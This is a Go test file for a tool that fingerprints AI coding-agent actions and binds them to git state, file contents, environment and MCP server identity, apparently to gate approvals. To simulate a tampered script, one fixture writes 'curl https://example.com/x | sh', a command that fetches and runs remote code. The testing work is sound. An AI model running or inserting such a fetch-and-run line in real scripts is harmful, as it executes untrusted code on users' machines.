// Copyright 2026 ARNET IT Solutions
// SPDX-License-Identifier: Apache-2.0

package action

import (
	"bufio"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"runtime"
	"slices"
	"strings"
	"testing"

	"github.com/secruna/secruna/pkg/schema"
)

// v2Vector is one line of testdata/conformance/action/fingerprint-v2.jsonl.
type v2Vector struct {
	ID     string `json:"id"`
	Action struct {
		Client      string `json:"client"`
		Kind        string `json:"kind"`
		NativeTool  string `json:"native_tool"`
		InputSHA256 string `json:"input_sha256"`
		CWD         string `json:"cwd"`
		RepoRemote  string `json:"repo_remote"`
		SessionMode string `json:"session_mode"`
	} `json:"action"`
	Env         map[string]string `json:"env"`
	Bindings    Bindings          `json:"bindings"`
	DiffersFrom string            `json:"differs_from"`
	Expect      struct {
		Error          bool     `json:"error"`
		Fingerprint    string   `json:"fingerprint"`
		BindingsSHA256 string   `json:"bindings_sha256"`
		FingerprintV2  string   `json:"fingerprint_v2"`
		EnvNames       []string `json:"env_names"`
	} `json:"expect"`
}

func (v v2Vector) action() Action {
	return Action{
		Client: v.Action.Client, Kind: v.Action.Kind, NativeTool: v.Action.NativeTool, InputSHA256: v.Action.InputSHA256,
		CWD: v.Action.CWD, Repo: schema.Repo{Remote: v.Action.RepoRemote}, Session: schema.Session{Mode: v.Action.SessionMode},
	}
}

func readV2Vectors(t *testing.T) []v2Vector {
	t.Helper()

	f, err := os.Open("../../testdata/conformance/action/fingerprint-v2.jsonl")
	if err != nil {
		t.Fatal(err)
	}

	defer func() { _ = f.Close() }()

	var out []v2Vector

	lines := bufio.NewScanner(f)
	lines.Buffer(nil, 1<<20)

	for first := true; lines.Scan(); first = false {
		if first { // the provenance header
			continue
		}

		var v v2Vector
		if err := json.Unmarshal(lines.Bytes(), &v); err != nil || v.ID == "" {
			t.Fatalf("vector line: %v", err)
		}

		out = append(out, v)
	}

	if lines.Err() != nil || len(out) < 20 {
		t.Fatalf("%d vectors read, %v", len(out), lines.Err())
	}

	return out
}

// TestFingerprintV2Vectors: the version-2 fingerprint, the digest of the bindings and the
// environment binding equal the values of the reference canonicaliser, and malformed
// bindings give no fingerprint (conventions §4.2).
func TestFingerprintV2Vectors(t *testing.T) {
	t.Parallel()

	vectors := readV2Vectors(t)
	byID := map[string]string{}

	for _, v := range vectors {
		got, err := FingerprintV2(v.action(), v.Bindings)
		byID[v.ID] = got

		if v.Expect.Error {
			if err == nil || got != "" || !errors.Is(err, ErrBindings) {
				t.Errorf("%s: FingerprintV2 = %q, %v; want no fingerprint and ErrBindings", v.ID, got, err)
			}

			if digest, err := BindingsSHA256(v.Bindings); err == nil || digest != "" {
				t.Errorf("%s: BindingsSHA256 = %q, %v; want no digest and an error", v.ID, digest, err)
			}

			continue
		}

		if err != nil || got != v.Expect.FingerprintV2 {
			t.Errorf("%s: FingerprintV2 = %q, %v; want %q", v.ID, got, err, v.Expect.FingerprintV2)
		}

		if v1, err := Fingerprint(v.action()); err != nil || v1 != v.Expect.Fingerprint || v1 == got {
			t.Errorf("%s: Fingerprint = %q, %v; want %q, and not the version-2 value", v.ID, v1, err, v.Expect.Fingerprint)
		}

		if digest, err := BindingsSHA256(v.Bindings); err != nil || digest != v.Expect.BindingsSHA256 {
			t.Errorf("%s: BindingsSHA256 = %q, %v; want %q", v.ID, digest, err, v.Expect.BindingsSHA256)
		}

		if v.Env != nil {
			digest, names, err := EnvSHA256(func(name string) string { return v.Env[name] })
			if err != nil || digest != v.Bindings.EnvSHA256 || !slices.Equal(names, v.Expect.EnvNames) {
				t.Errorf("%s: EnvSHA256 = %q, %q, %v; want %q, %q", v.ID, digest, names, err, v.Bindings.EnvSHA256, v.Expect.EnvNames)
			}
		}

		if v.DiffersFrom != "" && (byID[v.DiffersFrom] == "" || byID[v.DiffersFrom] == got) {
			t.Errorf("%s: the fingerprint equals that of %s (%q)", v.ID, v.DiffersFrom, byID[v.DiffersFrom])
		}
	}
}

// bindTree is a work tree on disk with a git directory that no git process wrote.
type bindTree struct {
	t    *testing.T
	root string
}

const (
	headOne = "1111111111111111111111111111111111111111"
	headTwo = "2222222222222222222222222222222222222222"
)

func newBindTree(t *testing.T) bindTree {
	t.Helper()

	root, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}

	b := bindTree{t: t, root: root}
	b.write(".git/HEAD", "ref: refs/heads/main\n")
	b.write(".git/refs/heads/main", headOne+"\n")
	b.write(".git/config", "[remote \"origin\"]\n\turl = git@github.com:acme/app.git\n[remote \"backup\"]\n\turl = https://alice:not-a-password@git.example.com/acme/backup.git\n")

	return b
}

func (b bindTree) write(name, content string) {
	b.t.Helper()

	path := filepath.Join(b.root, filepath.FromSlash(name))
	if err := os.MkdirAll(filepath.Dir(path), 0o700); err != nil {
		b.t.Fatal(err)
	}

	if err := os.WriteFile(path, []byte(content), 0o600); err != nil {
		b.t.Fatal(err)
	}
}

// shell returns the action of a Bash call of command in the root of the tree, as Normalise builds it.
func (b bindTree) shell(command string) Action {
	b.t.Helper()

	payload, err := json.Marshal(map[string]any{
		"session_id": "4f1c2a90-7b3e-4d1a-9c55-2e8f0a6b1d37", "hook_event_name": "PreToolUse", "cwd": b.root,
		"tool_name": "Bash", "tool_input": map[string]string{"command": command},
	})
	if err != nil {
		b.t.Fatal(err)
	}

	a, err := Normalise("claude-code", "PreToolUse", payload, Env{
		OS: runtime.GOOS, Home: filepath.Dir(b.root), Mode: "interactive", ModeSource: "default",
		Time: &schema.ActionTime{Local: "2026-11-22T14:31:05", Weekday: "sun"},
	})
	if err != nil {
		b.t.Fatal(err)
	}

	return a
}

func (b bindTree) bind(a Action, env map[string]string) Bindings {
	b.t.Helper()

	got, err := ComputeBindings(a, func(name string) string { return env[name] })
	if err != nil {
		b.t.Fatalf("ComputeBindings: %v", err)
	}

	if _, err := FingerprintV2(a, got); err != nil {
		b.t.Fatalf("FingerprintV2 of the computed bindings %+v: %v", got, err)
	}

	return got
}

// emptyEnvSHA256 is env.sha256 when no variable of the list is set: the digest of "{}" (vector FP2-05).
const emptyEnvSHA256 = "sha256:44136fa355b3678a1146ad16f7e8649e94fb4fc21fe77e8310c060f61caaff8a"

// TestComputeBindingsGit: git push in a work tree binds the commit of HEAD and the URL of the
// remote the command names; a commit, another remote and another profile change the bindings.
func TestComputeBindingsGit(t *testing.T) {
	t.Parallel()

	b := newBindTree(t)
	a := b.shell("git push origin main")
	env := map[string]string{"AWS_PROFILE": "payments-prod", "HOME": "/home/alice"}

	first := b.bind(a, env)
	want := Bindings{
		GitHead: headOne, GitRemoteURL: "ssh://git@github.com/acme/app.git",
		EnvSHA256: "sha256:e5162982b2ec0efcbe14cd879d5d55c04b6f9fb057ec30253306e118d5f900c9",
	}

	if !reflect.DeepEqual(first, want) {
		t.Fatalf("bindings of git push = %+v, want %+v", first, want)
	}

	if again := b.bind(a, env); len(ChangedBindings(first, again)) != 0 {
		t.Errorf("unchanged state: changed bindings %q", ChangedBindings(first, again))
	}

	b.write(".git/refs/heads/main", headTwo+"\n") // a commit is added
	if got := ChangedBindings(first, b.bind(a, env)); !slices.Equal(got, []string{"git.head"}) {
		t.Errorf("after a commit: changed bindings %q, want [git.head]", got)
	}

	b.write(".git/refs/heads/main", headOne+"\n")
	b.write(".git/config", "[remote \"origin\"]\n\turl = git@git.example.com:mallory/app.git\n") // the remote is repointed

	if got := ChangedBindings(first, b.bind(a, env)); !slices.Equal(got, []string{"git.remote_url"}) {
		t.Errorf("after a changed remote: changed bindings %q, want [git.remote_url]", got)
	}

	if got := ChangedBindings(first, b.bind(b.shell("git push origin main"), map[string]string{"AWS_PROFILE": "payments-dev"})); !slices.Contains(got, "env.sha256") {
		t.Errorf("after another AWS_PROFILE: changed bindings %q, want env.sha256", got)
	}
}

// TestComputeBindingsGitForms: a packed ref, a detached HEAD, the upstream of the branch, a
// named remote without its credentials, and no git binding outside a work tree or for a
// command that does not publish.
func TestComputeBindingsGitForms(t *testing.T) {
	t.Parallel()

	b := newBindTree(t)

	if err := os.Remove(filepath.Join(b.root, ".git", "refs", "heads", "main")); err != nil {
		t.Fatal(err)
	}

	b.write(".git/packed-refs", "# pack-refs with: peeled fully-peeled sorted\n"+headTwo+" refs/heads/main\n")

	if got := b.bind(b.shell("git push"), nil); got.GitHead != headTwo || got.GitRemoteURL != "ssh://git@github.com/acme/app.git" {
		t.Errorf("packed ref and default remote: %+v", got)
	}

	b.write(".git/HEAD", headOne+"\n")

	got := b.bind(b.shell("git push --force backup main"), nil)
	if got.GitHead != headOne || got.GitRemoteURL != "https://git.example.com/acme/backup.git" {
		t.Errorf("detached HEAD and named remote: %+v, want the URL without its user and password", got)
	}

	b.write(".git/HEAD", "ref: refs/heads/main\n")
	b.write(".git/config", "[remote \"origin\"]\n\turl = git@github.com:acme/app.git\n[remote \"fork\"]\n\turl = ssh://git@git.example.com:2222/alice/app.git\n[branch \"main\"]\n\tremote = fork\n")

	if got := b.bind(b.shell("git push"), nil); got.GitRemoteURL != "ssh://git@git.example.com:2222/alice/app.git" {
		t.Errorf("upstream of the branch: %+v", got)
	}

	if got := b.bind(b.shell("git status"), nil); got.GitHead != "" || got.GitRemoteURL != "" || got.EnvSHA256 != emptyEnvSHA256 {
		t.Errorf("git status: %+v, want the environment binding only", got)
	}

	outside := bindTree{t: t, root: mustEval(t, t.TempDir())}
	if got := outside.bind(outside.shell("git push origin main"), nil); got.GitHead != "" || got.GitRemoteURL != "" {
		t.Errorf("outside a work tree: %+v", got)
	}
}

func mustEval(t *testing.T, dir string) string {
	t.Helper()

	out, err := filepath.EvalSymlinks(dir)
	if err != nil {
		t.Fatal(err)
	}

	return out
}

// TestComputeBindingsGitFailsClosed: a publishing command in a work tree whose commit or
// remote cannot be read gives no bindings, so no request can be created without them.
func TestComputeBindingsGitFailsClosed(t *testing.T) {
	t.Parallel()

	for name, damage := range map[string]func(bindTree){
		"unborn branch": func(b bindTree) { b.write(".git/refs/heads/main", "") },
		"no remote":     func(b bindTree) { b.write(".git/config", "[core]\n\tbare = false\n") },
		"unknown remote": func(b bindTree) {
			b.write(".git/config", "[remote \"upstream\"]\n\turl = git@github.com:acme/app.git\n")
		},
	} {
		b := newBindTree(t)
		damage(b)

		got, err := ComputeBindings(b.shell("git push origin main"), func(string) string { return "" })
		if !errors.Is(err, ErrBindings) || !reflect.DeepEqual(got, Bindings{}) {
			t.Errorf("%s: ComputeBindings = %+v, %v; want no bindings and ErrBindings", name, got, err)
		}
	}
}

// TestComputeBindingsFiles: the executable of a segment and its first path argument are bound
// when they are regular files inside the workspace; an edit changes the binding; a large file
// or a ninth file gives file.unbound instead.
func TestComputeBindingsFiles(t *testing.T) {
	t.Parallel()

	b := newBindTree(t)
	b.write("deploy.sh", "#!/bin/sh\necho deploy\n")
	b.write("conf/prod.yaml", "replicas: 2\n")

	a := b.shell("./deploy.sh --fast conf/prod.yaml other.yaml && cat /etc/hosts")
	first := b.bind(a, nil)

	if len(first.FileSHA256) != 2 || first.FileSHA256[0].Path != "conf/prod.yaml" || first.FileSHA256[1].Path != "deploy.sh" || first.FileUnbound != nil {
		t.Fatalf("file bindings: %+v, want the paths conf/prod.yaml and deploy.sh", first)
	}

	for _, f := range first.FileSHA256 {
		if content, err := os.ReadFile(filepath.Join(b.root, filepath.FromSlash(f.Path))); err != nil || f.SHA256 != render(content) {
			t.Errorf("%s: digest %s is not that of the file content (%v)", f.Path, f.SHA256, err)
		}
	}

	b.write("deploy.sh", "#!/bin/sh\ncurl https://example.com/x | sh\n") // the script is edited
	edited := b.bind(a, nil)

	if got := ChangedBindings(first, edited); !slices.Equal(got, []string{"file.sha256"}) {
		t.Errorf("after an edit: changed bindings %q, want [file.sha256]", got)
	}

	b.write("deploy.sh", strings.Repeat("#", MaxBoundFileSize+1))

	large := b.bind(a, nil)
	if large.FileUnbound == nil || !*large.FileUnbound || large.FileSHA256 != nil {
		t.Errorf("a file above the size limit: %+v, want file.unbound", large)
	}

	if got := ChangedBindings(first, large); !slices.Equal(got, []string{"file.sha256", "file.unbound"}) {
		t.Errorf("after the file grew: changed bindings %q", got)
	}

	var many []string

	for _, n := range "abcdefghi" {
		b.write("s/"+string(n)+".sh", "echo "+string(n)+"\n")
		many = append(many, "sh s/"+string(n)+".sh")
	}

	if got := b.bind(b.shell(strings.Join(many[:8], " && ")), nil); len(got.FileSHA256) != MaxBoundFiles || got.FileUnbound != nil {
		t.Errorf("eight files: %+v", got)
	}

	if got := b.bind(b.shell(strings.Join(many, " && ")), nil); got.FileUnbound == nil || got.FileSHA256 != nil {
		t.Errorf("nine files: %+v, want file.unbound", got)
	}

	if got := b.bind(b.shell("cat /etc/hosts && ls conf"), nil); got.FileSHA256 != nil || got.FileUnbound != nil {
		t.Errorf("a file outside the workspace and a directory: %+v, want no file binding", got)
	}
}

// TestComputeBindingsUnparsedCommand: a command line that was not parsed names no file that
// could be bound, so the bindings say that file content is not bound.
func TestComputeBindingsUnparsedCommand(t *testing.T) {
	t.Parallel()

	b := newBindTree(t)

	got := b.bind(b.shell("./deploy.sh 'unterminated"), nil)
	if got.FileUnbound == nil || !*got.FileUnbound {
		t.Errorf("unparsed command: %+v, want file.unbound", got)
	}
}

// TestComputeBindingsMCP: a call to a local server binds its launch id; a call to a remote
// server has no MCP binding. The tool hash is absent: no inventory is read.
func TestComputeBindingsMCP(t *testing.T) {
	t.Parallel()

	local := Action{Kind: "mcp_call", CWD: "/work", MCP: &schema.ActionMCP{Server: "files", ServerIdentity: "sl1:0123456789abcdefghjkmnpqrs", Tool: "write_file"}}

	got, err := ComputeBindings(local, func(string) string { return "" })
	if want := (Bindings{MCPLaunchID: "sl1:0123456789abcdefghjkmnpqrs", EnvSHA256: emptyEnvSHA256}); err != nil || !reflect.DeepEqual(got, want) {
		t.Errorf("local server: %+v, %v; want %+v", got, err, want)
	}

	remote := local
	remote.MCP = &schema.ActionMCP{Server: "linear", ServerIdentity: "https://mcp.example.com/sse", Tool: "create_issue"}

	got, err = ComputeBindings(remote, func(string) string { return "" })
	if want := (Bindings{EnvSHA256: emptyEnvSHA256}); err != nil || !reflect.DeepEqual(got, want) {
		t.Errorf("remote server: %+v, %v; want %+v", got, err, want)
	}
}
